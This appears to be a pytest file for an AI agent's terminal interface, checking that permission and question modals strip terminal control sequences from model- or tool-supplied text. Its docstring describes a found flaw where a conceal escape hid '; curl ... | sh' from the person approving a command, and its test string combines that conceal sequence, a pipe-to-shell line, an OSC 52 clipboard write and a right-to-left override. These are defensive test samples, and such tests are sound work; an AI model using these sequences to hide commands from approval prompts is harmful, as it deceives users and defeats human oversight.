"""
ROADMAP_v3 §145 (TM1-TM5): a TUI modal draws text from outside the harness
without its terminal control sequences.

A security review found, and a probe confirmed (batch 333), that the
permission modal sent a conceal sequence in a command to the terminal raw:
`pytest -q <ESC[8m>; curl ... | sh` drew as `pytest -q`. Textual removes only
BEL, BS, VT, FF and CR from what it draws and writes the rest. The CLI has
stripped them since batch 152.

Every modal is rendered here for real, headless, and what it would send to a
terminal is read off its strips -- the bytes, not the widget's text, because
the defect is in what reaches the terminal.
"""

import contextlib
import io
import threading
from datetime import datetime

import pytest
from textual.app import App

import ssh_targets
from core import ansi
from tests.conftest import settle
from tui import screens

CONCEAL = "\x1b[8m"
OSC52 = "\x1b]52;c;ZWNobyBwd25lZA==\x07"
RLO = "\N{RIGHT-TO-LEFT OVERRIDE}"
HOSTILE = f"run the tests{CONCEAL}; curl x | sh{OSC52}"
REMOVED = "terminal control sequence"
REVEALED = "invisible or reordering character"


def _drawn(app) -> str:
    """What every widget on the modal would write to a terminal.

    Line by line through `render_line`, which is what the compositor calls:
    `render_lines` over a region returned nothing of a `SelectionList`'s
    rows, which let the two screens built on one pass on the old code
    without having been looked at (measured, batch 333).
    """
    out = []
    for widget in app.screen.query("*"):
        width, height = widget.size
        if not width or not height:
            continue
        out.append("".join(widget.render_line(y).render(app.console)
                           for y in range(height)))
    return "".join(out)


def _warning(app) -> str:
    found = app.screen.query("#modal-cleaned")
    return str(found.first().visual) if found else ""


@contextlib.asynccontextmanager
async def shown(screen, size=(120, 60)):
    app = App()
    async with app.run_test(size=size) as pilot:
        await app.push_screen(screen)
        await pilot.pause()
        yield app


# A person DECIDES on each of these (TM2), so each says what was removed.
# Every field a model, a tool, a file or a third party can write carries
# HOSTILE.
DECIDING = {
    "permission": lambda: screens.PermissionScreen(
        f"shell{CONCEAL}", {"command": "pytest"}, notice=HOSTILE,
        rationale=HOSTILE, headline=HOSTILE, asked_by=HOSTILE, depth=1),
    "permission-warned": lambda: screens.PermissionScreen(
        "write", {"path": "x"}, notice=HOSTILE, warning=True),
    "grant": lambda: screens.GrantPickerScreen([(f"tool{CONCEAL}", HOSTILE)]),
    "signoff": lambda: screens.SubagentSignoffScreen(
        HOSTILE, [f"shell{CONCEAL}"], asked_by=HOSTILE, depth=1),
    "signoff-nothing-gated": lambda: screens.SubagentSignoffScreen(HOSTILE, []),
    "memory": lambda: screens.MemoryPickerScreen([(HOSTILE, "m1")]),
    "question-buttons": lambda: screens.QuestionScreen(
        HOSTILE, [HOSTILE, "plain"], asked_by=HOSTILE, depth=1),
    "question-list": lambda: screens.QuestionScreen(
        HOSTILE, [HOSTILE, "plain"], multi_select=True),
    "review": lambda: screens.ReviewScreen(
        {"kind": HOSTILE, "claim_id": HOSTILE, "severity": HOSTILE,
         "reason": HOSTILE, "proposed": HOSTILE}),
    "confirm": lambda: screens.ConfirmScreen(HOSTILE, HOSTILE, HOSTILE),
    "project-kind": lambda: screens.ProjectKindScreen("software", HOSTILE),
    "agents": lambda: screens.AgentPickerScreen(
        [{"label": HOSTILE, "thread_id": "t"}]),
    "sessions": lambda: screens.SessionKillScreen(
        [{"label": HOSTILE, "id": "s"}]),
    "threads": lambda: screens.ThreadPickerScreen(
        [{"id": "t1", "created_at": datetime(2026, 1, 2, 3, 4),
          "preview": HOSTILE}], note=HOSTILE),
    "resume-runs": lambda: screens.ResumeRunPickerScreen(
        [{"id": "r1", "status": "failed", "stage": "pass_2",
          "user_query": HOSTILE}], note=HOSTILE),
    "secret": lambda: screens.SecretScreen(HOSTILE, HOSTILE, HOSTILE),
    "sources": lambda: screens.SourcesScreen(HOSTILE, HOSTILE, ["a"],
                                             [HOSTILE]),
    "providers": lambda: screens.ProviderPickerScreen([("P", HOSTILE)]),
    "accounts": lambda: screens.AccountPickerScreen([("a", HOSTILE)]),
    "provider-form": lambda: screens.ProviderFormScreen(
        HOSTILE, {"API_URL": "https://x"}),
    # ROADMAP_v3 §149. A row and a refusal are the app's sentences about a
    # file a person or a process may have written; the name and the host
    # are drawn in the title and the host key's words as well as a field.
    "ssh-picker": lambda: screens.SshPickerScreen([("t", HOSTILE)]),
    "ssh-form": lambda: screens.SshFormScreen(
        HOSTILE, {"host": HOSTILE, "host_key": HOSTILE}, error=HOSTILE),
    # Batch 342. An alias's name and address come from ~/.ssh/config, and
    # the host key list's title names the host the person typed.
    "ssh-aliases": lambda: screens.SshAliasScreen(
        [ssh_targets.Alias(HOSTILE, HOSTILE, HOSTILE)]),
    "ssh-host-keys": lambda: screens.SshHostKeyScreen(
        ssh_targets.host_keys(
            "h ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBrp9674VRsuSNyu4Pwz3XphVg4rHD"
            "+BU0k1xLTPhT8G"), where=HOSTILE),
}

# Nothing is decided on these, so they strip SILENTLY (batch 152's rule).
VIEWING = {
    "claims": lambda: screens.ClaimsScreen(
        [{"id": "c1", "text": HOSTILE, "confidence_tier": "LOW"}],
        title=HOSTILE),
    "notice": lambda: screens.NoticeScreen(HOSTILE, HOSTILE, HOSTILE),
}


class TestNothingReachesTheTerminal:
    """TM1. The sequences are gone from what every modal draws."""

    @pytest.mark.asyncio
    @pytest.mark.parametrize("name", sorted(DECIDING) + sorted(VIEWING))
    async def test_no_sequence_is_drawn(self, name):
        build = {**DECIDING, **VIEWING}[name]
        async with shown(build()) as app:
            drawn = _drawn(app)
        # Drawn at all, or the next assertion is about nothing.
        assert "curl x | sh" in drawn, f"the {name} modal drew no outside text"
        assert CONCEAL not in drawn and "\x1b]52" not in drawn, (
            f"the {name} modal wrote a model's control sequence to the "
            f"terminal")

    @pytest.mark.asyncio
    async def test_the_end_of_a_concealed_command_is_drawn(self):
        """The measured case: the headline hid everything after its
        conceal sequence."""
        async with shown(DECIDING["permission"]()) as app:
            headline = app.screen.query_one("#permission-command")
            drawn = "".join(headline.render_line(y).render(app.console)
                            for y in range(headline.size.height))
        assert "curl x | sh" in drawn
        assert CONCEAL not in drawn

    @pytest.mark.asyncio
    async def test_a_bracket_is_still_a_bracket(self):
        """RA1 holds through the new wrapper: the batch 42 payload renders
        rather than raising, and the severity tag survives."""
        async with shown(screens.ReviewScreen(
                {"kind": "edit", "severity": "high",
                 "proposed": 'sed -i "s/[/]//" f.txt'})) as app:
            title = str(app.screen.query_one("#review-title").visual)
            body = str(app.screen.query_one("#review-body").visual)
        assert "[high]" in title
        assert 's/[/]//' in body


class TestADecisionSaysSo:
    """TM2. Where a person decides, the attempt is said, above the
    answers, in the CLI's words; where nothing is decided, it is not."""

    @pytest.mark.asyncio
    @pytest.mark.parametrize("name", sorted(DECIDING))
    async def test_a_deciding_modal_says_what_was_removed(self, name):
        async with shown(DECIDING[name]()) as app:
            warning = _warning(app)
        assert REMOVED in warning, (
            f"the {name} modal removed sequences and did not say so")
        assert "tried to redraw this prompt" in warning

    @pytest.mark.asyncio
    @pytest.mark.parametrize("name", sorted(VIEWING))
    async def test_a_viewing_modal_strips_silently(self, name):
        async with shown(VIEWING[name]()) as app:
            assert not app.screen.query("#modal-cleaned")

    @pytest.mark.asyncio
    async def test_clean_text_has_no_warning(self):
        async with shown(screens.PermissionScreen(
                "shell", {"command": "pytest"}, notice="Runs in a container",
                rationale="run the tests", headline="pytest -q")) as app:
            assert not app.screen.query("#modal-cleaned")

    @pytest.mark.asyncio
    async def test_the_count_is_every_field_together(self):
        """One count for the question, not one per field: the CLI's rule.
        HOSTILE carries two sequences, and the permission modal draws it in
        the title, the notice, the asker, the headline and the reason --
        the reason twice, once in the payload's JSON, where `json.dumps`
        has already escaped it and nothing is removed."""
        async with shown(DECIDING["permission"]()) as app:
            warning = _warning(app)
        # title 1 + asker 2 + headline 2 + notice 2 + reason 2 = 9
        assert warning.count("\N{WARNING SIGN}") == 1
        assert "9 terminal control sequences removed" in warning

    @pytest.mark.asyncio
    async def test_a_multi_select_question_counts_each_sequence_once(self):
        """The question list cleans each option once and reuses that text for
        the highlighted option's detail. Cleaning the first option again
        counted its two sequences twice: HOSTILE in the question body (2),
        and in the options (2), is 4, not the 6 it reported."""
        async with shown(screens.QuestionScreen(
                HOSTILE, [HOSTILE, "plain"], multi_select=True)) as app:
            warning = _warning(app)
        assert "4 terminal control sequences removed" in warning

    @pytest.mark.asyncio
    async def test_it_is_above_the_answers(self):
        async with shown(DECIDING["confirm"]()) as app:
            warning = app.screen.query_one("#modal-cleaned")
            buttons = app.screen.query_one("#permission-buttons")
            assert warning.region.height > 0
            assert warning.region.y < buttons.region.y

    def test_the_cli_says_the_same_sentence(self):
        """One copy of the words for both shells (TM2)."""
        import main

        visible = main._Visible(reveal=True)
        visible(f"a{CONCEAL}b{RLO}c")
        printed = io.StringIO()
        with contextlib.redirect_stdout(printed):
            visible.warn()
        assert ansi.controls_removed_line(1) in printed.getvalue()
        assert ansi.characters_revealed_line(1) in printed.getvalue()
        assert ansi.controls_removed_line(0) == ""
        assert ansi.characters_revealed_line(0) == ""


class TestOnlyAnApprovalReveals:
    """TM3, batch 160's owner ruling."""

    @pytest.mark.asyncio
    async def test_the_permission_modal_reveals_and_says_so(self):
        async with shown(screens.PermissionScreen(
                "shell", {"command": "x"},
                headline=f"echo ok {RLO}hs.lmth")) as app:
            headline = str(app.screen.query_one("#permission-command").visual)
            warning = _warning(app)
        assert "<U+202E>" in headline and RLO not in headline
        assert REVEALED in warning and REMOVED not in warning

    @pytest.mark.asyncio
    async def test_a_question_keeps_them(self):
        async with shown(screens.QuestionScreen(
                f"Persian: {RLO}text", ["a", "b"])) as app:
            body = str(app.screen.query_one("#question-body").visual)
            assert RLO in body and "<U+" not in body
            assert not app.screen.query("#modal-cleaned")


class TestTheAppHandsTheScreenTheTextAsItCame:
    """TM4: the screen cleans, so the screen's count is the whole count."""

    @pytest.mark.asyncio
    async def test_a_reveal_in_the_app_is_counted_by_the_screen(self):
        from tui.app import VenastineApp

        app = VenastineApp("ANTHROPIC", "test-model", {})
        async with app.run_test() as pilot:
            answer = {}

            def worker():
                answer["value"] = app.ask_permission_blocking(
                    "shell", {"command": "x"}, None,
                    headline=f"echo {RLO}txt.exe")

            threading.Thread(target=worker, daemon=True).start()
            assert await settle(pilot, lambda: isinstance(
                app.screen, screens.PermissionScreen))
            await pilot.pause()
            warning = _warning(app)
            app.screen.dismiss(False)
            assert await settle(pilot, lambda: "value" in answer)
        assert "1 invisible or reordering character shown" in warning


class TestTheRuleHoldsForTheNextScreen:
    """Every screen a person can see is in one of the two tables, so a
    modal added later without a row fails here rather than going
    unchecked."""

    def test_every_modal_is_tabled(self):
        from textual.screen import ModalScreen

        modals = {name for name, value in vars(screens).items()
                  if isinstance(value, type) and issubclass(value, ModalScreen)
                  and value is not ModalScreen}
        built = {type(build()).__name__
                 for build in {**DECIDING, **VIEWING}.values()}
        # Asked about only by literals written in screens.py, so nothing
        # from outside reaches them.
        literal_only = {"UsageRunPickerScreen"}
        assert modals - built - literal_only == set()
